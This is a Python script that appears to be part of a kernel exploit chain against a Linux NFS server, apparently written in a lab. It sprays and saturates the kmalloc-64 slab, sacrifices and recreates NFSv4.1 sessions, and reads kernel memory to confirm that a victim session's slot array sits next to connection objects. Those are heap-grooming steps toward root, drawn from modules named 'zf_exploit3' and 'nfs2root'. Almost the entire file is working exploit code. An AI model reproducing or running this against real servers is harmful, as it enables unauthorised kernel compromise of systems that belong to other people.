#!/usr/bin/env python3
"""sat_probe3: sacrifice -> re-saturate kmalloc-64 to free==0 -> bare victim
CREATE.  Checks pages==1 and whether the victim conn page is slot_page+1.
Root + TF_KC=1.  Env: S3_N, S3_FILL.
"""
import os
import struct
import sys

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
N = int(os.environ.get("S3_N", "4"))
os.environ["TF_KC"] = "1"
os.environ.setdefault("TF_QUIET", "1")
sys.argv = [sys.argv[0], HOST, str(PORT), "endgame"]
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, "/home/lab/nfs2root/experiments")
import tf2_endgame2 as T   # noqa: E402
import zf_exploit3 as Z    # noqa: E402
import chain2 as C2        # noqa: E402
import e1_tmpbuf as E      # noqa: E402
import tf2_chain as TC     # noqa: E402

K = T.KCX
CACHED, SLOTS = 100, 42
TAG = 0x53330000


def f64():
    return (TC.slabinfo().get("kmalloc-64") or {}).get("free")


def f96():
    return (TC.slabinfo().get("kmalloc-96") or {}).get("free")


def pinfo(pg):
    p = K.page(pg) or {}
    try:
        mem = K.read(pg, 0x1000)
    except Exception:                                    # noqa: BLE001
        mem = b""
    nconn = sum(1 for o in range(0, len(mem) - 0x40 + 1, 0x40)
                if C2.is_conn(mem, o) is not None)
    return p, nconn, sum(1 for b in mem if b)


def saturate(ch, tagbase):
    total = 0
    for _ in range(80):
        f = f64()
        if f == 0:
            break
        _s, made = E.spray_names(ch, min(64, max(1, f or 64)),
                                 tag=tagbase + total, sock=ch.cn)
        total += made
        if made == 0:
            break
    return total


def main():
    ch = T._new_chain()
    ch.fill96(n=int(os.environ.get("S3_FILL", "96")), why="s3")
    print("[s3] fill f96=%s f64=%s" % (f96(), f64()), flush=True)
    guard, _c, _r = ch.cn.create_session(CACHED, SLOTS, "guard")
    hits = 0
    for k in range(N):
        n1 = saturate(ch, TAG + (k << 12))
        sac, _c, _r = ch.cn.create_session(CACHED, SLOTS, "sac")
        st, body, _f = ch.cn.call([C2.op_destroy_session(sac)], label="sacdestroy")
        n2 = saturate(ch, TAG + (k << 12) + 0x800)
        fv = f64()
        sid, cached, reqs = ch.cn.create_session(CACHED, SLOTS, "v%d" % k)
        s = K.sess(sid)
        if not s:
            print("[s3] k=%d n1=%d n2=%d f64=%s session?" %
                  (k, n1, n2, fv), flush=True)
            continue
        slots = [K.q(s + 176 + 8 * i) for i in range(SLOTS)]
        X = slots[0] & ~0xFFF
        npages = len({a & ~0xFFF for a in slots})
        p1, c1, nz1 = pinfo(X + 0x1000)
        hit = (p1.get("objects") == 64 and c1 > 0)
        hits += hit
        print("[s3] k=%d n1=%d n2=%d f64=%s f96=%s pages=%d X=%#x "
              "X+1=%r conns=%d nz=%d %s" %
              (k, n1, n2, fv, f96(), npages, X, p1, c1, nz1,
               "HIT" if hit else ""), flush=True)
    print("[s3] SUMMARY hits=%d/%d" % (hits, N), flush=True)
    T._drop_chain(ch)
    return 0


if __name__ == "__main__":
    sys.exit(main())
